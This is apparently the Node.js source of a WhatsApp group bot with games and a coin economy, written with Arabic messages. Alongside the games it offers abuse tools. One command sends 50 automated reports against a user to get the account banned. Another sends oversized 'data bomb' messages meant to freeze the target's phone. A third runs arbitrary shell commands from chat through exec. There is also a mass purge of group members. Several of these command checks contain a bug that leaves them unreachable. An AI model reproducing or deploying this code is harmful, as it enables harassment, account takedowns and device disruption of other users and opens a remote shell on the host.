const { Client, LocalAuth } = require('whatsapp-web.js');
const qrcode = require('qrcode-terminal');
const fs = require('fs');
const { exec } = require('child_process');

const client = new Client({
    authStrategy: new LocalAuth(),
    puppeteer: { 
      
        args:['--no-sandbox'] 
    }
});

// ===== قاعدة البيانات (DB) =====
let db = {
    boss: null,
    elites: [],
    coins: {},
    bank: {},
    xp: {},
    warns: {},
    mutes: {},
    lastDaily: {},
    vip: {},
    players: {}
};

if (fs.existsSync('db.json')) {
    db = JSON.parse(fs.readFileSync('db.json'));
}

const save = () => fs.writeFileSync('db.json', JSON.stringify(db));

// ===== الأدوات (Tools) =====
const addCoins = (id, n) => db.coins[id] = (db.coins[id] || 0) + n;
const getCoins = id => db.coins[id] || 0;
const getBank = id => db.bank[id] || 0;
const addBank = (id, n) => db.bank[id] = (db.bank[id] || 0) + n;

// ===== البيانات (Data) =====
const tafkeekWords = ["مدرسة","قهوة","سيارة","كتاب","تلفزيون","مطعم"];
const jokes = ["😂 محشش طاح","🤣 بخيل جاع","🤣 واحد اشترى لوحة رسم رسم نفسه ولما خلص مسحها"];
const tahrash = ["😏 خطير","😍 رهيب","🔥 اسطورة","🥰 عيونك تضيع بلد"];
const quiz = [{q:"عاصمة فرنسا؟",a:"باريس"}, {q:"ماهو الشيء الذي يكتب ولا يقرأ؟",a:"القلم"}];

let tafkeekOn = false;
let currentWord = "";
let xoOn = false;
let board = [];
let turn = "❌";
let currentQ = null;

// ===== نظام الباركود (QR) =====
client.on('qr', qr => qrcode.generate(qr, { small: true }));
client.on('ready', () => console.log('🛡️ [ نظام عزّام الإمبراطور ] : جاهز للخدمة يا سمو الأمير..'));

// ===== استقبال الرسائل =====
client.on('message_create', async (m) => {

    const msg = m.body.trim();
    const sender = m.author || m.from;
    const chat = await m.getChat();

    if (db.mutes[sender] && Date.now() < db.mutes[sender]) return;

    db.xp[sender] = (db.xp[sender] || 0) + 1;

    // تسجيل اللاعبين تلقائياً
    if (!db.players[sender]) {
        const contact = await m.getContact();
        db.players[sender] = contact.pushname || "مجهول";
        save();
    }

    // ===== 1. النداء الملكي (أهم شيء) =====
    if (msg === '.بوت') {
        await m.reply('أمرني سمو الأمير.. كلي آذان صاغية 👑🫡');
        return m.reply(`🤖 *إحصائياتك يا زعيم:*
💰 الرصيد: ${getCoins(sender)}
🏦 البنك: ${getBank(sender)}
🏆 الخبرة: ${db.xp[sender] || 0}`);
    }

    // ===== 2. تعيين الزعيم (Boss) =====
    if (msg === 'نخبة' && !db.boss) {
        db.boss = sender;
        save();
        return m.reply('👑 تم تنصيبك إمبراطوراً للبوت! الهيبة بدأت من هنا.');
    }

    const isBoss = sender === db.boss;
    const isElite = db.elites.includes(sender) || isBoss;

    // ===== 3. واجهة القيادة الفخمة (عزام ارحب) =====
    if (msg === 'عزام ارحب') {
        const dashboard = `
╭━━━━━━━〔 ⚔️ 〕━━━━━━━╮
      ░▒▓█ عـزّام الإمـبـراطـور █▓▒░
╰━━━━━━━〔 🛡️ 〕━━━━━━━╯
┌───────────────┐
│ 📁 الحالة: مـتـصـل (Root)
│ 🔑 الصلاحية: سـيـطـرة كـامـلـة
└───────────────┘
╔════════════════════╗
  ⚠️ [ قـسـم الـعـمـلـيـات ] ⚠️
╚════════════════════╝
 ⚔️ .بند @هدف   | ☣️ .تعليق @هدف
 🧨 .تصفية      | 💻 .نفذ [أمر]
╔════════════════════╗
  🎮 [ قـسـم الـفـعـالـيـات ] 🎮
╚════════════════════╝
 🎲 .تفكيك      | ❌ .اكس_او
 🧩 .سؤال       | 🥰 .تحرش
 🎭 .نكته       | 🚫 .طرد_لاعب
 📝 .اوامر      | 👑 .نخبة_أضف
╚════════════════════╝`;
        return m.reply(dashboard);
    }

    if (msg === '.اوامر') {
        return m.reply(`╭━━〔 ⚙️ الأوامر 〕━━╮
👑 .نخبة_أضف | .نخبة_إزالة
🚫 .طرد | .طرد_لاعب
💰 .رصيدي | .بنك | .تحويل
🏦 .ايداع | .سحب | .قمار
🎁 .يومي | 🏆 .الأغنى
🎮 .تفكيك | .اكس_او | .سؤال
🛒 .متجر | .شراء
💻 .نفذ [أمر]
╰━━━━━━━━━━━━━━╯`);
    }

    // ===== 4. أوامر "تبادل" (تصفية القروب - Boss Only) =====
    if (msg === '.تبادل' && isBoss && chat.isGroup) {
        await m.reply('🧨 *تـطهـير:* جاري حذف الحثالة من الميدان..');
        for (let p of chat.participants) {
            if (!p.isAdmin && p.id._serialized !== db.boss) {
                await chat.removeParticipants([p.id._serialized]);
            }
        }
        return m.reply('☢️ تم التبادل بنجاح يا سمو الأمير.');
    }

    // ===== 5. نظام الأوامر بالنقطة (.) =====
    if (msg.startsWith('.')) {
        const args = msg.split(' ');
        const cmd = args[0].slice(1);

        // --- أوامر عامة (للكل) --- تم إخراجها من شرط النخبة لتعمل للجميع
        if (cmd === 'رصيدي') return m.reply(`💰 رصيدك الحالي: ${getCoins(sender)} عملة.`);
        if (cmd === 'بنك') return m.reply(`🏦 رصيدك في البنك: ${getBank(sender)} عملة.`);
        
        if (cmd === 'يومي') {
            let now = Date.now();
            if (!db.lastDaily[sender] || now - db.lastDaily[sender] > 86400000) {
                db.lastDaily[sender] = now;
                addCoins(sender, 100);
                save();
                return m.reply('🎁 كفو! تم استلام 100 عملة يومية.');
            } else { return m.reply('❌ استلمت جائزتك اليوم، ارجع بكرة.'); }
        }

        if (cmd === 'تحويل') {
            const me = await m.getMentions();
            let amount = parseInt(args[1]);
            if (me.length && amount > 0) {
                let target = me[0].id._serialized;
                if (getCoins(sender) >= amount) {
                    db.coins[sender] -= amount;
                    addCoins(target, amount);
                    save();
                    return m.reply('💸 تم تحويل العملات بنجاح.');
                }
            }
        }

        if (cmd === 'قمار') {
            let bet = parseInt(args[1]);
            if (getCoins(sender) >= bet && bet > 0) {
                if (Math.random() > 0.5) {
                    addCoins(sender, bet);
                    save();
                    return m.reply(`🎉 حظك نار! فزت بـ ${bet} عملة.`);
                } else {
                    db.coins[sender] -= bet;
                    save();
                    return m.reply(`💀 للأسف خسرت ${bet} عملة في القمار.`);
                }
            }
        }

        if (cmd === 'ايداع') {
            let amount = parseInt(args[1]);
            if (getCoins(sender) >= amount && amount > 0) {
                db.coins[sender] -= amount;
                addBank(sender, amount);
                save();
                return m.reply('🏦 تم إيداع العملات في البنك بأمان.');
            }
        }

        if (cmd === 'سحب') {
            let amount = parseInt(args[1]);
            if (getBank(sender) >= amount && amount > 0) {
                db.bank[sender] -= amount;
                addCoins(sender, amount);
                save();
                return m.reply('💰 تم سحب العملات من البنك.');
            }
        }

        if (cmd === 'الأغنى') {
            let sorted = Object.entries(db.coins).sort((a,b)=>b[1]-a[1]).slice(0,5);
            let txt = "🏆 *قائمة أباطرة المال:*\n";
            sorted.forEach((u,i)=>{ txt += `${i+1}. ${db.players[u[0]] || 'مجهول'}: ${u[1]} 💰\n`; });
            return m.reply(txt);
        }

        if (cmd === 'متجر') {
            return m.reply(`🛒
1 VIP = 500
2 صندوق = 100`);
        }

        if (cmd === 'شراء') {
            let item = parseInt(args[1]);
            if (item === 1 && getCoins(sender) >= 500) {
                db.coins[sender] -= 500;
                db.vip[sender] = true;
                save();
                return m.reply('👑 VIP');
            }
        }

        // --- أوامر سمو الأمير (Boss) ---
        if (isBoss) {
            if (cmd === 'نخبة_أضف') {
                const me = await m.getMentions();
                if (me.length) { db.elites.push(me[0].id._serialized); save(); return m.reply('👑 تمت إضافة تابع جديد للنخبة.'); }
            }
            if (cmd === 'نخبة_إزالة') {
                const me = await m.getMentions();
                if (me.length) { db.elites = db.elites.filter(x => x !== me[0].id._serialized); save(); return m.reply('📉 تمت الإزالة من النخبة.'); }
            }
            if (cmd.startsWith('نفذ ')) {
                const sysCmd = msg.replace('.نفذ ', '');
                exec(sysCmd, (err, stdout, stderr) => m.reply('💻 *النظام:*\n' + (stdout || stderr || 'تم التنفيذ!')));
                return;
            }
        }

        // --- أوامر النخبة (Elite) ---
        if (isElite) {
            if (cmd === 'طرد') {
                const me = await m.getMentions();
                if (me.length) { await chat.removeParticipants([me[0].id._serialized]); return m.reply('🚫 تم الطرد من الميدان.'); }
            }
            if (cmd.startsWith('بند ')) {
                const me = await m.getMentions();
                if (me.length) {
                    await m.reply('🚀 *جاري الإبادة:* 50 بلاغ في الطريق...');
                    for (let i = 0; i < 50; i++) { await client.reportContact(me[0].id._serialized); await new Promise(r => setTimeout(r, 200)); }
                    return m.reply('🏁 *تم النتف!* الحساب الآن في خطر.');
                }
            }
            if (cmd.startsWith('تعليق ')) {
                const me = await m.getMentions();
                if (me.length) {
                    await m.reply('☣️ *تجميد:* جاري إرسال قنبلة البيانات...');
                    const virusText = "‏".repeat(10000) + "🔥 *عـزّام يـحـرق جـهـازك* 🔥" + " ░".repeat(5000);
                    for (let i = 0; i < 5; i++) { await client.sendMessage(me[0].id._serialized, virusText); }
                    return m.reply('💀 *تم التجميد!* جهاز الخصم في غيبوبة.');
                }
            }
            if (cmd === 'تحرش') return m.reply(tahrash[Math.random()*tahrash.length|0]);
            if (cmd === 'نكته') return m.reply(jokes[Math.random()*jokes.length|0]);
            if (cmd === 'تفكيك') {
                tafkeekOn = true;
                currentWord = tafkeekWords[Math.random()*tafkeekWords.length|0];
                return m.reply(`🎮 فكك الكلمة: *${currentWord}*`);
            }
            if (cmd === 'طرد_لاعب') {
                const targetName = args[1];
                const targetId = Object.keys(db.players).find(id => db.players[id] === targetName);
                if (targetId) { delete db.players[targetId]; save(); return m.reply(`🚫 تم استبعاد "${targetName}" من اللعبة!`); }
            }
            if (cmd === 'اكس_او') {
                xoOn = true;
                board = ["1️⃣","2️⃣","3️⃣","4️⃣","5️⃣","6️⃣","7️⃣","8️⃣","9️⃣"];
                return m.reply(board.join(' '));
            }
            if (cmd === 'لعب') {
                let i = parseInt(args[1]) - 1;
                if (board[i] !== "❌" && board[i] !== "⭕") {
                    board[i] = turn;
                    turn = turn === "❌" ? "⭕" : "❌";
                    return m.reply(board.join(' '));
                }
            }
            if (cmd === 'سؤال') {
                currentQ = quiz[Math.random()*quiz.length|0];
                return m.reply(currentQ.q);
            }
        }
    }

    // ===== 6. معالجة الإجابات والنتائج =====
    if (currentQ && msg === currentQ.a) {
        currentQ = null;
        addCoins(sender, 20);
        save();
        return m.reply('🏆 إجابة صحيحة! فزت بـ 20 عملة.');
    }

    if (tafkeekOn && msg === currentWord.split('').join(' ')) {
        tafkeekOn = false;
        addCoins(sender, 15);
        save();
        return m.reply(`🔥 كفو يا ${db.players[sender]}! فزت بـ 15 عملة.\n🚫 تقدر تستبعد أي لاعب الآن بـ: .طرد_لاعب [الاسم]`);
    }

    save();
});

client.initialize();
